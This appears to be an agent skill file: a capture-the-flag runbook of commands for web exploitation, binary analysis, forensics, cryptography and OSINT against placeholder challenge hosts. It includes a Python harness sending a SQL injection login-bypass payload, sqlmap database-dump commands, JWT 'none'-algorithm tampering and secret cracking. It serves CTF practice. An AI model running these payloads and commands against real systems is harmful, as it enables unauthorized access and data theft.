---
name: ctf-master
description: Tactical CTF execution runbook providing rapid-fire commands, active Web CTF exploitation harnesses, headless browser automation, and category-specific solve recipes across Windows 11 and Kali Linux WSL2.
---

# CTF Master: Tactical Execution Runbook

This skill is the rapid operational runbook for executing immediate CTF challenge triage, active web exploitation, headless browser automation, binary analysis, and cryptanalysis.

---

## 1. Web CTF Active Exploitation Runbook

### Headless Browser Automation (Playwright + System Chrome)
```powershell
# 1. Render client-side JS and dump full DOM tree:
python ./ctf-work/scripts/browser_agent.py --url "http://challenge.ctf" --dump-dom

# 2. Capture full-page screenshot of rendered challenge interface:
python ./ctf-work/scripts/browser_agent.py --url "http://challenge.ctf" --screenshot "./ctf-work/output/evidence.png"

# 3. Extract cookies, session tokens, localStorage, and sessionStorage:
python ./ctf-work/scripts/browser_agent.py --url "http://challenge.ctf" --storage

# 4. Run local browser verification test:
python ./ctf-work/scripts/browser_agent.py --test
```

### Python Requests Exploitation Harness Template
```python
import requests
import re

TARGET = "http://challenge.ctf:8000"
PROXIES = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"} # Burp Suite proxy

s = requests.Session()
# 1. Fetch initial CSRF token or session cookie
r = s.get(f"{TARGET}/login")
csrf = re.search(r'name="csrf_token" value="([^"]+)"', r.text).group(1) if 'csrf_token' in r.text else None

# 2. Authenticate or inject payload
data = {"username": "admin' OR '1'='1'--", "password": "x"}
if csrf: data["csrf_token"] = csrf

r_auth = s.post(f"{TARGET}/login", data=data)

# 3. Extract Flag
flag_match = re.search(r'(flag\{[^\}]+\}|CTF\{[^\}]+\})', r_auth.text, re.IGNORECASE)
if flag_match:
    print(f"[+] FLAG: {flag_match.group(1)}")
```

### High-Speed Fuzzing & SQLi via Kali WSL2
```powershell
# Fuzz endpoints and hidden routes with ffuf:
./ctf-work/scripts/kali_exec.ps1 ffuf -u "http://target.ctf/FUZZ" -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,401,403

# Fuzz URL parameters:
./ctf-work/scripts/kali_exec.ps1 ffuf -u "http://target.ctf/page?FUZZ=test" -w /usr/share/wordlists/dirb/common.txt -fs 1234

# Automated SQL Injection with sqlmap:
./ctf-work/scripts/kali_exec.ps1 sqlmap -u "http://target.ctf/item?id=1" --batch --dbs
./ctf-work/scripts/kali_exec.ps1 sqlmap -u "http://target.ctf/item?id=1" -D target_db --dump

# JWT Token Tampering via jwt_tool:
python ./ctf-tools/jwt_tool/jwt_tool.py <TOKEN> -X a  # Test 'none' algorithm
python ./ctf-tools/jwt_tool/jwt_tool.py <TOKEN> -C -d /usr/share/wordlists/rockyou.txt  # Crack HMAC secret
```

---

## 2. Binary Exploitation (Pwn) Tactical Runbook
```powershell
# 1. Check mitigations:
./ctf-work/scripts/kali_exec.ps1 checksec --file=./ctf-work/challenges/pwn/vuln

# 2. Find ROP gadgets:
./ctf-work/scripts/kali_exec.ps1 ROPgadget --binary=./ctf-work/challenges/pwn/vuln --ropchain

# 3. Disassemble with Radare2:
./ctf-work/scripts/kali_exec.ps1 r2 -qc "aaa; afl; pdf @main" ./ctf-work/challenges/pwn/vuln
```

---

## 3. Digital Forensics & Steganography Runbook
```powershell
# 1. Check embedded files in image/firmware:
./ctf-work/scripts/kali_exec.ps1 binwalk -e ./ctf-work/challenges/forensics/chall.img

# 2. Check metadata:
./ctf-work/scripts/kali_exec.ps1 exiftool ./ctf-work/challenges/forensics/chall.png

# 3. LSB Steganography extraction (PNG/BMP):
./ctf-work/scripts/kali_exec.ps1 zsteg -a ./ctf-work/challenges/forensics/chall.png

# 4. PCAP packet stream extraction:
./ctf-work/scripts/kali_exec.ps1 tshark -r ./ctf-work/challenges/forensics/traffic.pcap -Y "http.request" -T fields -e http.host -e http.request.uri
```

---

## 4. Cryptography Tactical Runbook
```powershell
# RSA attack suite:
python ./ctf-tools/RsaCtfTool/RsaCtfTool.py -n <N> -e <e> --uncipher <ciphertext>

# Solve modular constraint / SMT with Z3:
python -c "from z3 import *; s = Solver(); ..."
```

---

## 5. OSINT Reconnaissance Runbook
```powershell
# Username search across platforms:
sherlock <username> --output ./ctf-work/output/sherlock_<username>.txt

# Domain certificate history via OSINT MCP:
# In conversation: Call crtsh_search(domain="target.com")
# Historical URLs: Call wayback_urls(domain="target.com")
```

---

## 6. Reference Library Search & Exploit Playbooks
```powershell
# 1. Search the 25-resource CTF reference library (SHA-256 deduplicated, providers excluded):
python ./ctf-work/scripts/search_references.py --query "heap FSOP" --deep --unique
python ./ctf-work/scripts/search_references.py --query "LWE lattice" --category Crypto --deep --unique
python ./ctf-work/scripts/search_references.py --query "SSRF bypass" --deep --unique

# Audit content-hash duplication across reference library:
python ./ctf-work/scripts/deduplicate_references.py

# 2. Query Jagiello CTF Skills Playbooks directly:
# Web: ./ctf-tools/reference-repos/ljagiello-ctf-skills/ctf-web/
# Pwn: ./ctf-tools/reference-repos/ljagiello-ctf-skills/ctf-pwn/
# Crypto: ./ctf-tools/reference-repos/ljagiello-ctf-skills/ctf-crypto/
# Reverse: ./ctf-tools/reference-repos/ljagiello-ctf-skills/ctf-reverse/
# Forensics: ./ctf-tools/reference-repos/ljagiello-ctf-skills/ctf-forensics/

# 3. Access Curated Attack Payloads:
# Location: ./ctf-work/reference-library/payloads/payloads.md
# WAF Bypass: ./ctf-work/reference-library/payloads/waf-bypass-protocol.md
```

---

## 7. REA Reverse Engineering Workflows
```powershell
# 1. On-Demand REA Reverse Engineering MCP Server:
npx -y rea-agents@6.10.1 mcp

# 2. REA Evidence Analysis & Decompilation:
# - Native Binary Function Matching: compare_functions / match_native_functions
# - Android APK Decompilation & Signatures: verify:apk-signature
# - EVM Bytecode & Smart Contract Metadata: verify:evm:interface
# - WebAssembly Artifact Inspection: verify:wasm:artifact
# - Offline Playwright Trace Inspection: inspect_playwright_trace
```
